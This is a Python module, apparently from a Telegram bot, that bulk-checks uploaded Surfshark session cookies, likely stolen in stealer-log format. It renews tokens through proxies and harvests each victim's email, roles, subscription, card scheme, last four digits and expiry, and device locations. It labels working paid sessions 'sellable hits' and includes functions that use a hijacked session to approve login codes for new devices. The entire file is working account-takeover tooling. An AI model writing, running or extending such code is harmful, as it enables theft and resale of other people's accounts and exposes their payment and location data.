"""Surfshark session checker for @NexaLoginn_bot.

Requests only, no browser, no cloudscraper. Surfshark's web session
is recognised from the ``_sstk`` (access JWT, ~2h) and ``_ssrtk``
(refresh JWT, ~1y) cookies on .surfshark.com. The access token is
sent as ``Authorization: Bearer`` on every call and is used in
memory only — NEVER printed, logged, or put in any capture dict.

Auth (all verified live 2026-12-07, see below):
  - ``_sstk`` payload: {iat, exp, username, id, t}. The API
    recognises it: GET /v1/auth/validate with a live one is 200,
    with an expired one 401 "Expired JWT Token".
  - ``_ssrtk`` payload: {iat, exp, username, id, rt}. The API
    does NOT accept it as a Bearer token on account endpoints
    (401 "Invalid JWT Token") and it is NOT accepted in a JSON
    body or as a cookie — it only works on the renew endpoint.
  - POST https://api.surfshark.com/v1/auth/renew with
    ``Authorization: Bearer <_ssrtk>`` and an empty body -> 200
    {"token", "renewToken"}: a fresh full access token (same
    claims shape as ``_sstk``). Proven repeatedly with the same
    refresh token — renewing does NOT invalidate ``_ssrtk``.
    (The WireGuard scripts send {"pubKey": ...} here; the body
    is optional and the module sends none, so nothing is
    registered on the account.)
  - If ``_sstk`` is still unexpired it is used directly; the
    refresh token is only used when the access token is expired
    or missing.

Real endpoints (all verified live 2026-12-07):
  - GET  https://api.surfshark.com/v1/server/user
         200 with a valid token ({ip, isp, countryCode, country,
         region, currency, city, zipCode, secured, torrent,
         restricted}); 401 without one. NOTE: this reflects the
         REQUEST IP, not the account — never shown as the
         account country.
  - GET  https://my.surfshark.com/account/api/v2/account/users/me
         200 with a valid token ({email, id, externalId,
         daysAfterSignup, admin, twoFactorAuth, roles,
         availableRoles, passwordUpdatedAt, allowPromotion,
         language, billingInfo, technologies, userServices,
         serviceCredentials}); 401 without one. The
         ``serviceCredentials`` (manual VPN login username +
         password) are NEVER included in capture output.
  - GET  https://my.surfshark.com/account/api/v1/payment/subscriptions/current
         200 with a valid token (full subscription: name, status,
         type, expiresAt, recurring, recurringFrequency,
         expiresInMonths, expiresIn, activeTrial, productPlanId,
         packageId, frequency, frequencyUnit, displayFrequency,
         startingBonus, renewable, upgradable, taxCountry,
         price{amount, currency}, tax, orders[] with
         nextPaymentDetails/paymentDetails incl. payment provider
         name/code/type, card scheme/type/last-4/expiry);
         401 without one. The version segment matters:
         /account/api/payment/... (no version) is 404.
  - GET  https://my.surfshark.com/account/api/v1/token/user-device
         200 with a valid token (device list: name, deviceId,
         deviceBrand, deviceModel, platform, build, version,
         country, city, antivirus, type, current, lastActiveAt,
         firstLocation, lastLocation, id, createdAt, updatedAt);
         401 without one.
  - GET  https://api.surfshark.com/v1/server/clusters
         200 without auth (public server list, no account data).
  - api.surfshark.com/v1/account/* does NOT exist: every
    /v1/account/* path is 404 with a valid token (the 401 seen
    without auth comes from the auth middleware running before
    routing, not from a real route). The website account API
    lives under my.surfshark.com/account/api/{v1|v2}/...

  - POST https://my.surfshark.com/account/api/v1/account/authorization/create
         (empty body, Bearer) -> 200 {"expiresAfter": 300,
         "code": "<6-char>", "hash": "<opaque>"}: mints a device
         login code for the session (the code the new device
         shows). The same route works on
         https://api.surfshark.com/v1/account/authorization/create.
  - POST https://my.surfshark.com/account/api/v1/account/authorization/assign
         {"code": "<6-char>"} (Bearer) -> 200 with an EMPTY body
         when the code is accepted (the device is logged in).
         An unknown/expired code returns 404 (empty body on v1,
         {"code": 404, "message": "Not Found"} on v2/v3) — the
         404 IS the invalid-code verdict, not a missing route
         (proven live: fresh codes created via /create returned
         200 on /assign, dummy codes returned 404). The same
         route works on
         https://api.surfshark.com/v1/account/authorization/assign.

Device login code (NOT a TV activation code): Surfshark is a
VPN, so there is no TV-pin flow. What it has is a 6-character
device login code (my.surfshark.com, "Use your already-logged-in
device: Enter a login code", refreshes every 5 minutes, also
usable on the website, with a QR option). The new device (TV,
phone, browser) shows the code; a LOGGED-IN device approves it
by entering the code in Settings -> My account -> Enter login
code. The web app does this in two calls (found in the
my.surfshark.com JS bundles, acct bundle module 68707 export
"t" -> account/authorization/assign): POST
.../account/authorization/create mints {code, hash,
expiresAfter: 300}, and POST .../account/authorization/assign
{"code": ...} submits it. Both are implemented below as
create_login_code() and submit_login_code().

Capture (never invented; "—" for unexposed fields): email, user
ID, external ID, days since signup, admin, 2FA, roles, language,
password updated at, subscription (name, status, type, expires,
recurring, frequency, trial, renewable, upgradable, price,
tax country), payment (provider name/code/type, card scheme,
card type, last-4, card expiry), orders (count, latest order
price/expiry), devices (full list, no cap). The HOOD-style file
header (Email/Country/Plan/Expires/Trial) is kept as fallback
capture and is always superseded by live data when available.
The raw cookies, the access/refresh tokens, the service
credentials and any paymentToken are NEVER included in capture.
"""

import base64
import json
import re
import urllib.parse
from datetime import datetime, timezone

import requests

import proxyconf  # noqa: E402  (central proxy config + fallback)
import uiformat  # noqa: E402

SURFSHARK_TIMEOUT = 20
MAX_ACCOUNTS_PER_CODE = 30  # kept for symmetry with other modules

API_BASE = "https://api.surfshark.com/v1"
ACCOUNT_API = "https://my.surfshark.com/account/api"
RENEW_URL = API_BASE + "/auth/renew"
VALIDATE_URL = API_BASE + "/auth/validate"
SERVER_USER_URL = API_BASE + "/server/user"
ME_URL = ACCOUNT_API + "/v2/account/users/me"
SUBSCRIPTION_URL = ACCOUNT_API + "/v1/payment/subscriptions/current"
DEVICES_URL = ACCOUNT_API + "/v1/token/user-device"
CREATE_LOGIN_CODE_URL = (ACCOUNT_API
                         + "/v1/account/authorization/create")
SUBMIT_LOGIN_CODE_URL = (ACCOUNT_API
                         + "/v1/account/authorization/assign")

_LOGIN_CODE_RE = re.compile(r"^[A-Za-z0-9]{6}$")

USER_AGENT = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
              "AppleWebKit/537.36 (KHTML, like Gecko) "
              "Chrome/128.0.0.0 Safari/537.36")

REQUIRED_COOKIES = ("_sstk", "_ssrtk")
TOKEN_COOKIES = ("_sstk", "_ssrtk")

_SSTK_RE = re.compile(r"_sstk=([^;\s]+)", re.IGNORECASE)
_SSRTK_RE = re.compile(r"_ssrtk=([^;\s]+)", re.IGNORECASE)
_HEADER_RE = re.compile(
    r"^\s*[–\-]\s*(Email|Country|Plan|Expires|Trial)\s*:\s*(.+?)\s*$",
    re.IGNORECASE | re.MULTILINE)


def _decode_jwt_payload(token):
    """Decoded JWT payload dict, or {} when unusable. Never raises."""
    try:
        parts = (token or "").split(".")
        if len(parts) != 3:
            return {}
        raw = parts[1] + "=" * (-len(parts[1]) % 4)
        data = json.loads(base64.urlsafe_b64decode(raw))
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def _jwt_exp(token):
    """Expiry epoch of a JWT, or 0 when unreadable."""
    try:
        return int(_decode_jwt_payload(token).get("exp") or 0)
    except (TypeError, ValueError):
        return 0


def _epoch_to_date(value):
    """Epoch seconds (or ms) -> YYYY-MM-DD, or "" when unusable."""
    try:
        num = int(value)
    except (TypeError, ValueError):
        return ""
    if num > 10_000_000_000:  # milliseconds
        num //= 1000
    try:
        return datetime.fromtimestamp(num, tz=timezone.utc).strftime(
            "%Y-%m-%d")
    except (OverflowError, OSError, ValueError):
        return ""


def _looks_netscape(parts):
    return (len(parts) >= 7 and parts[0].lstrip("#").startswith(".")
            and parts[5] and parts[6])


def _json_cookies(obj):
    """Pull cookie name/value pairs out of a JSON export."""
    found = {}
    if isinstance(obj, dict):
        for key in ("cookies", "items", "data"):
            if isinstance(obj.get(key), list):
                for item in obj[key]:
                    found.update(_json_cookies(item))
        name = obj.get("name")
        value = obj.get("value")
        if isinstance(name, str) and isinstance(value, str):
            found[name] = value
        for key, value in obj.items():
            if isinstance(value, str) and key in TOKEN_COOKIES:
                found[key] = value
    elif isinstance(obj, list):
        for item in obj:
            found.update(_json_cookies(item))
    return found


def _regex_fallback(text):
    """Rescue _sstk/_ssrtk buried anywhere in free text."""
    found = {}
    for name, pattern in (("_sstk", _SSTK_RE), ("_ssrtk", _SSRTK_RE)):
        match = pattern.search(text or "")
        if match and match.group(1):
            found[name] = match.group(1)
    return found


def parse_surfshark_cookies_text(text):
    """Parse Surfshark cookies from messy/scattered text. Never raises.

    Handles Netscape tab-separated exports (skipping the header /
    comment lines, tolerating ``#HttpOnly_`` prefixes and
    space-separated lines), JSON exports, raw ``name=value`` header
    chunks, and free prose with a buried ``_sstk``/``_ssrtk``. The
    first value seen for a name wins (duplicates are the same
    session re-exported). The HOOD-style header (Email/Country/
    Plan/Expires/Trial) is returned under the ``_header`` key as
    fallback capture — it is unverified file metadata, always
    superseded by live data.
    """
    found = {}
    if not text:
        return found
    text = str(text)
    stripped = text.strip().lstrip("\ufeff")
    if stripped[:1] in ("[", "{"):
        try:
            found.update(_json_cookies(json.loads(stripped)))
        except Exception:
            pass
        if found.get("_sstk") or found.get("_ssrtk"):
            return found
    for raw in text.splitlines():
        line = raw.strip().lstrip("\ufeff")
        if not line:
            continue
        if line.startswith("#") and not line.startswith("#HttpOnly_"):
            continue
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        parts = line.split("\t")
        if len(parts) < 7:
            parts = line.split()
        if _looks_netscape(parts):
            name, value = parts[5], parts[6]
            if name and name not in found:
                found[name] = value
            continue
        if "=" in line and ";" in line:
            for chunk in line.split(";"):
                chunk = chunk.strip()
                if "=" not in chunk:
                    continue
                name, value = chunk.split("=", 1)
                name, value = name.strip(), value.strip().strip("\"'")
                if name and value and name not in found:
                    found[name] = value
            continue
        if "=" in line:
            name, value = line.split("=", 1)
            name, value = name.strip(), value.strip().strip("\"'")
            if name and value and name not in found:
                found[name] = value
    if not found.get("_sstk") and not found.get("_ssrtk"):
        found.update({k: v for k, v in _regex_fallback(text).items()
                      if k not in found})
    header = {}
    for match in _HEADER_RE.finditer(text):
        header[match.group(1).lower()] = match.group(2).strip()
    if header:
        found["_header"] = header
    return found


def parse_surfshark_cookies_bytes(data):
    """Parse Surfshark cookies from uploaded file bytes. Never raises."""
    if not data:
        return {}
    if isinstance(data, (bytes, bytearray)):
        for encoding in ("utf-8", "utf-8-sig", "latin-1"):
            try:
                return parse_surfshark_cookies_text(
                    bytes(data).decode(encoding))
            except Exception:
                continue
        return {}
    return parse_surfshark_cookies_text(data)


def surfshark_capture(cookies):
    """Best-effort capture from the cookies alone (no network).

    Email/user ID come from the access/refresh JWT payloads and
    the HOOD header; plan/expiry/country come from the header
    only and are unverified until the live check runs. No token
    value is ever copied into the returned dict.
    """
    cookies = cookies or {}
    account = {}
    for key in ("_sstk", "_ssrtk"):
        payload = _decode_jwt_payload(cookies.get(key) or "")
        if payload.get("username"):
            account.setdefault("email", payload["username"])
        if payload.get("id"):
            account.setdefault("user_id", payload["id"])
        exp = _jwt_exp(cookies.get(key) or "")
        if exp:
            account.setdefault("token_expires",
                               _epoch_to_date(exp))
    header = cookies.get("_header") or {}
    if isinstance(header, dict):
        if header.get("email"):
            account.setdefault("email", header["email"])
        if header.get("country"):
            account.setdefault("header_country", header["country"])
        if header.get("plan"):
            account.setdefault("header_plan", header["plan"])
        if header.get("expires"):
            account.setdefault("header_expires", header["expires"])
        if header.get("trial"):
            account.setdefault("header_trial", header["trial"])
    return account


def validate_cookies(cookies):
    """True when the file carries a Surfshark session token."""
    cookies = cookies or {}
    return bool(cookies.get("_sstk") or cookies.get("_ssrtk"))


def _auth_headers(token):
    return {
        "accept": "application/json",
        "user-agent": USER_AGENT,
        "Authorization": "Bearer %s" % token,
    }


def _default_request(cookies, method, url, payload=None, token=None):
    """One Surfshark API call. Returns {"status", "json"|None,
    "text", "error"|None}. The token travels as a header only,
    never in a query string or a log line."""
    try:
        session = proxyconf.make_session()
        resp = session.request(
            method, url, headers=_auth_headers(token or ""),
            json=payload if payload is not None else None,
            timeout=SURFSHARK_TIMEOUT)
    except Exception as exc:  # noqa: BLE001 - never crash the loop
        return {"status": None, "json": None, "text": "",
                "error": type(exc).__name__}
    data = None
    ctype = resp.headers.get("Content-Type", "")
    if "json" in ctype:
        try:
            data = resp.json()
        except Exception:
            data = None
    return {"status": resp.status_code, "json": data,
            "text": resp.text or "", "error": None}


def get_access_token(cookies, request_fn=None):
    """A live access token for this session, or None.

    Uses ``_sstk`` while it is still unexpired (60s margin);
    otherwise renews it through ``_ssrtk`` on
    POST /v1/auth/renew (empty body, 200 {"token",
    "renewToken"}). Renewing does not invalidate ``_ssrtk``
    (proven live: the same refresh token renewed ~10 times).
    Returns (token, detail).
    """
    req = request_fn or _default_request
    cookies = cookies or {}
    sstk = cookies.get("_sstk") or ""
    if sstk:
        import time
        if _jwt_exp(sstk) > time.time() + 60:
            return sstk, ""
    ssrtk = cookies.get("_ssrtk") or ""
    if not ssrtk:
        return None, "no Surfshark session token in the cookie file"
    try:
        resp = req(cookies, "POST", RENEW_URL, None, token=ssrtk)
    except Exception as exc:  # noqa: BLE001
        return None, "renew request failed: %s" % type(exc).__name__
    if resp.get("error"):
        return None, "renew request failed: %s" % resp["error"]
    if resp.get("status") == 401:
        return None, "session rejected (HTTP 401)"
    if resp.get("status") != 200:
        return None, "renew returned HTTP %s" % resp.get("status")
    data = resp.get("json") or {}
    token = data.get("token") or ""
    if not token:
        return None, "renew returned no token"
    return token, ""


def create_login_code(cookies, request_fn=None):
    """Mint a device login code for this session.

    POST .../v1/account/authorization/create (empty body,
    Bearer access token) -> 200 {"expiresAfter": 300, "code":
    "<6-char>", "hash": "<opaque>"}. The code is what a NEW
    device (TV, phone, browser) shows; it refreshes every 5
    minutes (expiresAfter is seconds). Returns {"ok", "verdict",
    "detail", "code", "hash", "expires_after"} with verdict in
    {"ok", "cookie_expired", "blocked", "failed"}. The code and
    hash are returned to the caller only — never logged.
    """
    req = request_fn or _default_request
    token, detail = get_access_token(cookies, req)
    if not token:
        return {"ok": False, "verdict": "cookie_expired",
                "detail": detail or "no live Surfshark session",
                "code": "", "hash": "", "expires_after": None}
    try:
        resp = req(cookies, "POST", CREATE_LOGIN_CODE_URL, None,
                   token=token)
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "create request failed: %s"
                          % type(exc).__name__,
                "code": "", "hash": "", "expires_after": None}
    if resp.get("error"):
        return {"ok": False, "verdict": "failed",
                "detail": "create request failed: %s" % resp["error"],
                "code": "", "hash": "", "expires_after": None}
    status = resp.get("status")
    if status == 401:
        return {"ok": False, "verdict": "cookie_expired",
                "detail": "session rejected (HTTP 401)",
                "code": "", "hash": "", "expires_after": None}
    if status == 403 and "URL Blocked" in (resp.get("text") or ""):
        return {"ok": False, "verdict": "blocked",
                "detail": "endpoint blocked here (HTTP 403 URL Blocked)",
                "code": "", "hash": "", "expires_after": None}
    if status != 200:
        return {"ok": False, "verdict": "failed",
                "detail": "create returned HTTP %s" % status,
                "code": "", "hash": "", "expires_after": None}
    data = resp.get("json") or {}
    code = data.get("code") or ""
    if not code:
        return {"ok": False, "verdict": "failed",
                "detail": "create returned no code",
                "code": "", "hash": "", "expires_after": None}
    return {"ok": True, "verdict": "ok", "detail": "",
            "code": code, "hash": data.get("hash") or "",
            "expires_after": data.get("expiresAfter")}


def submit_login_code(cookies, code, request_fn=None):
    """Submit a 6-char device login code from a LOGGED-IN session.

    This is the "Enter login code" step: the new device (TV,
    phone, browser) shows a code, and this session approves it.
    POST .../v1/account/authorization/assign {"code": "<6-char>"}
    (Bearer access token) -> 200 with an EMPTY body when the code
    is accepted (the device is now logged in). An unknown or
    expired code returns 404 — that IS the invalid-code verdict
    (proven live: fresh codes created via /create returned 200,
    dummy codes returned 404). Returns {"ok", "verdict",
    "detail"} with verdict in {"ok", "invalid_code",
    "cookie_expired", "blocked", "failed"}. The code is
    uppercased (the web form does the same) and is never logged.
    """
    req = request_fn or _default_request
    code = (code or "").strip().upper()
    if not _LOGIN_CODE_RE.match(code):
        return {"ok": False, "verdict": "failed",
                "detail": "login code must be 6 alphanumeric "
                          "characters"}
    token, detail = get_access_token(cookies, req)
    if not token:
        return {"ok": False, "verdict": "cookie_expired",
                "detail": detail or "no live Surfshark session"}
    try:
        resp = req(cookies, "POST", SUBMIT_LOGIN_CODE_URL,
                   {"code": code}, token=token)
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "verdict": "failed",
                "detail": "submit request failed: %s"
                          % type(exc).__name__}
    if resp.get("error"):
        return {"ok": False, "verdict": "failed",
                "detail": "submit request failed: %s" % resp["error"]}
    status = resp.get("status")
    if status == 200:
        return {"ok": True, "verdict": "ok",
                "detail": "login code accepted — the device is now "
                          "logged in"}
    if status == 404:
        return {"ok": False, "verdict": "invalid_code",
                "detail": "login code invalid or expired"}
    if status == 401:
        return {"ok": False, "verdict": "cookie_expired",
                "detail": "session rejected (HTTP 401)"}
    if status == 403 and "URL Blocked" in (resp.get("text") or ""):
        return {"ok": False, "verdict": "blocked",
                "detail": "endpoint blocked here (HTTP 403 URL Blocked)"}
    return {"ok": False, "verdict": "failed",
            "detail": "submit returned HTTP %s" % status}


def _money(amount, currency):
    """4055 + {code USD, fractionDigits 2} -> "40.55 USD"."""
    try:
        digits = int((currency or {}).get("fractionDigits") or 2)
        value = int(amount) / (10 ** digits)
        code = (currency or {}).get("code") or ""
        return ("%s %s" % (("%." + str(digits) + "f") % value, code)).strip()
    except (TypeError, ValueError):
        return ""


def _parse_me(body):
    """Parse GET .../v2/account/users/me. serviceCredentials are
    dropped on purpose (manual VPN login credentials)."""
    if not isinstance(body, dict):
        return {}
    return {
        "email": body.get("email") or "",
        "user_id": body.get("id") or "",
        "external_id": body.get("externalId") or "",
        "days_after_signup": body.get("daysAfterSignup"),
        "admin": body.get("admin"),
        "two_factor": (None if body.get("twoFactorAuth") is None
                       else bool(body.get("twoFactorAuth"))),
        "roles": body.get("roles") or [],
        "available_roles": body.get("availableRoles") or [],
        "password_updated_at": (body.get("passwordUpdatedAt") or "")[:10],
        "allow_promotion": body.get("allowPromotion"),
        "language": body.get("language") or "",
        "user_services": body.get("userServices") or [],
        "technologies": body.get("technologies") or [],
        "billing_info": body.get("billingInfo"),
    }


def _parse_payment_details(details):
    """One nextPaymentDetails/paymentDetails object -> flat fields.

    Only the provider name/code/type, the card scheme/type/last-4
    and the card expiry are kept. ``paymentToken`` is sensitive
    and is never copied.
    """
    if not isinstance(details, dict):
        return {}
    provider = details.get("paymentProvider") or {}
    out = {
        "payment_provider": provider.get("name") or "",
        "payment_provider_code": provider.get("code") or "",
        "payment_type": provider.get("type") or "",
        "card_scheme": details.get("scheme") or "",
        "card_type": details.get("cardType") or "",
        "card_last4": details.get("cardLastNumber") or "",
        "card_exp_month": details.get("cardExpiredMonth") or "",
        "card_exp_year": details.get("cardExpiredYear") or "",
    }
    return out


def _parse_subscription(body):
    """Parse GET .../v1/payment/subscriptions/current."""
    if not isinstance(body, dict):
        return {}
    out = {
        "plan": body.get("name") or "",
        "subscription_status": body.get("status") or "",
        "subscription_type": body.get("type") or "",
        "expires_at": (body.get("expiresAt") or "")[:10],
        "recurring": body.get("recurring"),
        "recurring_frequency": body.get("recurringFrequency"),
        "expires_in_months": body.get("expiresInMonths"),
        "active_trial": body.get("activeTrial"),
        "product_plan_id": body.get("productPlanId") or "",
        "package_id": body.get("packageId") or "",
        "frequency": body.get("frequency"),
        "frequency_unit": body.get("frequencyUnit") or "",
        "display_frequency": body.get("displayFrequency"),
        "starting_bonus": body.get("startingBonus"),
        "renewable": body.get("renewable"),
        "upgradable": body.get("upgradable"),
        "tax_country": body.get("taxCountry") or "",
        "tax_percentage": body.get("taxPercentage"),
        "price": _money((body.get("price") or {}).get("amount"),
                        (body.get("price") or {}).get("currency") or {}),
        "price_currency": ((body.get("price") or {}).get("currency")
                           or {}).get("code") or "",
        "tax_amount": _money((body.get("tax") or {}).get("amount"),
                             (body.get("tax") or {}).get("currency") or {}),
    }
    orders = body.get("orders") or []
    out["order_count"] = len(orders)
    if orders and isinstance(orders[0], dict):
        first = orders[0]
        out["order_expires_at"] = (first.get("expiresAt") or "")[:10]
        out["order_price"] = _money(
            (first.get("price") or {}).get("amount"),
            (first.get("price") or {}).get("currency") or {})
        out["order_customer_id"] = first.get("customerId") or ""
        for key, value in _parse_payment_details(
                first.get("nextPaymentDetails") or {}).items():
            if value not in (None, ""):
                out[key] = value
        for key, value in _parse_payment_details(
                first.get("paymentDetails") or {}).items():
            if value not in (None, "") and key not in out:
                out[key] = value
    expires_in = body.get("expiresIn") or {}
    if isinstance(expires_in, dict):
        out["expires_in_days"] = expires_in.get("days")
        out["expires_in_months_left"] = expires_in.get("months")
    return out


def _parse_devices(body):
    """Parse GET .../v1/token/user-device (a list)."""
    devices = []
    if not isinstance(body, list):
        return devices
    for item in body:
        if not isinstance(item, dict):
            continue
        first = item.get("firstLocation") or {}
        last = item.get("lastLocation") or {}
        devices.append({
            "name": item.get("name") or "",
            "device_id": item.get("deviceId") or "",
            "device_brand": item.get("deviceBrand") or "",
            "device_model": item.get("deviceModel") or "",
            "platform": item.get("platform") or "",
            "build": item.get("build") or "",
            "version": item.get("version") or "",
            "country": item.get("country") or "",
            "city": item.get("city") or "",
            "antivirus": item.get("antivirus"),
            "type": item.get("type") or "",
            "current": item.get("current"),
            "last_active_at": item.get("lastActiveAt") or "",
            "first_country": first.get("country") or "",
            "first_city": first.get("city") or "",
            "last_country": last.get("country") or "",
            "last_city": last.get("city") or "",
            "created_at": item.get("createdAt") or "",
            "updated_at": item.get("updatedAt") or "",
        })
    return devices


def _subscription_is_active(account):
    """Active = status active (or no status) and not expired."""
    status = str(account.get("subscription_status") or "").lower()
    if status in ("canceled", "cancelled", "expired"):
        return False
    if "expired" in str(account.get("subscription_type") or "").lower():
        return False
    expires = account.get("expires_at") or ""
    if expires:
        try:
            exp = datetime.strptime(expires, "%Y-%m-%d").replace(
                tzinfo=timezone.utc)
            if exp < datetime.now(timezone.utc):
                return False
        except ValueError:
            pass
    return True


def fetch_surfshark_capture(cookies, request_fn=None):
    """Full capture: me + subscription + devices.

    Returns {"account", "detail"} where account merges the cookie
    snapshot with the live endpoints. Any single endpoint failing
    does not kill the others; a 401 anywhere means the session is
    dead. The token is never in the returned account.
    """
    req = request_fn or _default_request
    account = surfshark_capture(cookies)
    token, detail = get_access_token(cookies, req)
    if not token:
        return account, detail
    for url, parser, key in (
            (ME_URL, _parse_me, None),
            (SUBSCRIPTION_URL, _parse_subscription, None),
            (DEVICES_URL, _parse_devices, "devices")):
        try:
            resp = req(cookies, "GET", url, None, token=token)
        except Exception as exc:  # noqa: BLE001
            detail = "request failed: %s" % type(exc).__name__
            continue
        if resp.get("error"):
            detail = "request failed: %s" % resp["error"]
            continue
        status = resp.get("status")
        if status == 401:
            return account, "session rejected (HTTP 401)"
        if status == 403 and "URL Blocked" in (resp.get("text") or ""):
            return account, "endpoint blocked here (HTTP 403 URL Blocked)"
        if status == 404:
            detail = "endpoint not available (HTTP 404)"
            continue
        if status != 200:
            detail = "endpoint returned HTTP %s" % status
            continue
        parsed = parser(resp.get("json"))
        if key:
            account[key] = parsed
        elif isinstance(parsed, dict):
            for field, value in parsed.items():
                if value not in (None, "", []):
                    account[field] = value
                elif field not in account:
                    account[field] = value
    devices = account.get("devices") or []
    account["device_count"] = len(devices)
    if account.get("email") or account.get("user_id"):
        account["status"] = "alive"
    return account, detail


def check_surfshark_session(cookies, request_fn=None):
    """Check one Surfshark session. Returns {"ok", "verdict",
    "detail", "account"} with verdict in {"ok", "expired",
    "cookie_expired", "blocked", "failed"}.

    "ok" = session alive AND subscription active. "expired" =
    session alive but the subscription is expired/cancelled
    (still a live session, not a sellable hit). A 401 means the
    session is dead; a 403 "URL Blocked" page means the endpoint
    is blocked from here (an infra block, not proof the cookie
    is dead).
    """
    if not validate_cookies(cookies):
        return {"ok": False, "verdict": "cookie_expired", "detail":
                "no Surfshark session token in the cookie file",
                "account": {}}
    account, detail = fetch_surfshark_capture(cookies, request_fn)
    if detail.startswith("session rejected"):
        return {"ok": False, "verdict": "cookie_expired",
                "detail": detail, "account": account}
    if detail.startswith("endpoint blocked"):
        return {"ok": False, "verdict": "blocked", "detail": detail,
                "account": account}
    if account.get("status") == "alive":
        if _subscription_is_active(account):
            return {"ok": True, "verdict": "ok",
                    "detail": "session alive, subscription active",
                    "account": account}
        return {"ok": False, "verdict": "expired",
                "detail": "session alive, subscription expired",
                "account": account}
    return {"ok": False, "verdict": "failed",
            "detail": detail or "session check failed",
            "account": account}


def check_one_account(cookies, request_fn=None):
    """Check one account (same shape as the other service modules)."""
    return check_surfshark_session(cookies, request_fn)


def check_accounts(accounts, progress_cb=None, check_fn=None):
    """Check many accounts. ``accounts`` is a list of {"cookies":
    {...}, "capture": {...}}. ``progress_cb`` is called as
    ``progress_cb(done, total, label)`` before each check. Returns
    {"results", "tried", "total"}. A check is read-only (the renew
    call only mints a fresh access token; it does not change the
    account or invalidate the refresh token).
    """
    accounts = list(accounts or [])
    total = len(accounts)
    check = check_fn or check_one_account
    results = []
    for idx, acc in enumerate(accounts, start=1):
        capture = acc.get("capture") or {}
        label = (capture.get("email") or capture.get("username")
                 or "account %d" % idx)
        if progress_cb is not None:
            try:
                progress_cb(idx, total, label)
            except Exception:
                pass
        res = check(acc.get("cookies") or {})
        merged = dict(capture or {})
        merged.update(res.get("account") or {})
        res = dict(res)
        res["account"] = merged
        results.append(res)
    return {"results": results, "tried": len(results), "total": total}


# ------------------------------------------------------------------ format

def _fmt(value, default="—"):
    if value is None or value == "":
        return default
    if isinstance(value, bool):
        return "Yes" if value else "No"
    return str(value)


def format_surfshark_progress(done, total, label=""):
    """One-line progress text for the bot's updating message."""
    pct = int(100 * done / total) if total else 0
    bar_len = 10
    filled = int(bar_len * done / total) if total else 0
    bar = "▰" * filled + "▱" * (bar_len - filled)
    text = "🔍 Checking: %d/%d  %s %d%%" % (done, total, bar, pct)
    if label:
        text += "\n%s" % label
    return text


def format_surfshark_success(account):
    """Success reply: FULL capture for one live Surfshark account.

    Everything the endpoints expose: account, subscription (incl.
    payment provider, card scheme/type/last-4/expiry), orders and
    the FULL device list (no cap). "—" for anything not exposed.
    The raw cookies, the access/refresh tokens, the service
    credentials and any paymentToken are NEVER printed here.
    """
    account = account or {}
    card = account.get("card_last4") or ""
    card_label = "—"
    if card:
        scheme = account.get("card_scheme") or ""
        ctype = account.get("card_type") or ""
        exp = ""
        if account.get("card_exp_month") and account.get("card_exp_year"):
            exp = "%s/%s" % (account.get("card_exp_month"),
                             account.get("card_exp_year"))
        card_label = " ".join(x for x in (scheme, ctype,
                                          "•••• " + card, exp) if x)
    rows = [
        ("Email", _fmt(account.get("email"))),
        ("User ID", _fmt(account.get("user_id"))),
        ("External ID", _fmt(account.get("external_id"))),
        ("Days since signup", _fmt(account.get("days_after_signup"))),
        ("Admin", _fmt(account.get("admin"))),
        ("2FA", _fmt(account.get("two_factor"))),
        ("Roles", _fmt(", ".join(account.get("roles") or []))),
        ("Language", _fmt(account.get("language"))),
        ("Password updated", _fmt(account.get("password_updated_at"))),
        ("Allow promotion", _fmt(account.get("allow_promotion"))),
        ("Status", "Alive"),
    ]
    sections = [{"header": "Account", "rows": rows,
                 "slot": "user", "fallback": "👤"}]
    freq = account.get("frequency")
    freq_label = ("—" if not freq else
                  "%s %s" % (freq, account.get("frequency_unit") or ""))
    rec_freq = account.get("recurring_frequency")
    rec_label = ("—" if not rec_freq else "%s months" % rec_freq)
    sub_rows = [
        ("Plan", _fmt(account.get("plan"))),
        ("Subscription", _fmt(account.get("subscription_status"))),
        ("Type", _fmt(account.get("subscription_type"))),
        ("Expires", _fmt(account.get("expires_at"))),
        ("Recurring", _fmt(account.get("recurring"))),
        ("Recurring every", rec_label),
        ("Plan length", freq_label),
        ("Trial", _fmt(account.get("active_trial"))),
        ("Renewable", _fmt(account.get("renewable"))),
        ("Upgradable", _fmt(account.get("upgradable"))),
        ("Price", _fmt(account.get("price"))),
        ("Tax country", _fmt(account.get("tax_country"))),
        ("Orders", _fmt(account.get("order_count"))),
        ("Payment provider", _fmt(account.get("payment_provider"))),
        ("Payment type", _fmt(account.get("payment_type"))),
        ("Card", card_label),
    ]
    sections.append({"header": "Subscription", "rows": sub_rows,
                     "slot": "pass", "fallback": "💳"})
    text = uiformat.capture_card(
        "Surfshark session alive!",
        sections,
        title_slot="success", title_fallback="✅")
    devices = account.get("devices") or []
    if devices:
        bullets = []
        for dev in devices:
            last = (dev.get("last_active_at") or "")[:10]
            bullets.append("%s — %s / %s — last seen %s" % (
                dev.get("name") or "—",
                dev.get("platform") or "—",
                dev.get("type") or "—",
                last or "—"))
        text += "\n<b>Devices (%d):</b>\n%s" % (
            len(devices),
            "\n".join("• %s" % b for b in bullets))
    return text


def format_surfshark_failure(verdict, tried=0, total=0, detail=""):
    """Failure reply for one account or a whole batch."""
    if verdict == "expired":
        headline = "Surfshark session alive, subscription expired"
    elif verdict == "cookie_expired":
        headline = "Surfshark session expired"
    elif verdict == "blocked":
        headline = "Surfshark check blocked here"
    else:
        headline = "Surfshark check failed"
    tried_line = ""
    if total:
        tried_line = "\nTried %d/%d account(s)." % (tried, total)
    text = ("<b>%s %s.</b>%s\n\n%s" % (
        uiformat.pe("error", "❌"), headline, tried_line,
        detail or ""))
    if verdict == "expired":
        text += ("\n\nThe session still works but the plan is over. "
                 "Re-export a FRESH Surfshark session from your "
                 "browser (stay logged in — do not log out) and send "
                 "the file again.")
    elif verdict == "cookie_expired":
        text += ("\n\nThe _sstk/_ssrtk cookies are dead or not a "
                 "logged-in session. Re-export a FRESH Surfshark "
                 "session from your browser (stay logged in — do not "
                 "log out) and send the file again.")
    elif verdict == "blocked":
        text += ("\n\nThis is an infra/proxy block on the Surfshark "
                 "endpoint, not proof the cookie is dead. Retry "
                 "later or from a network without that block.")
    return text
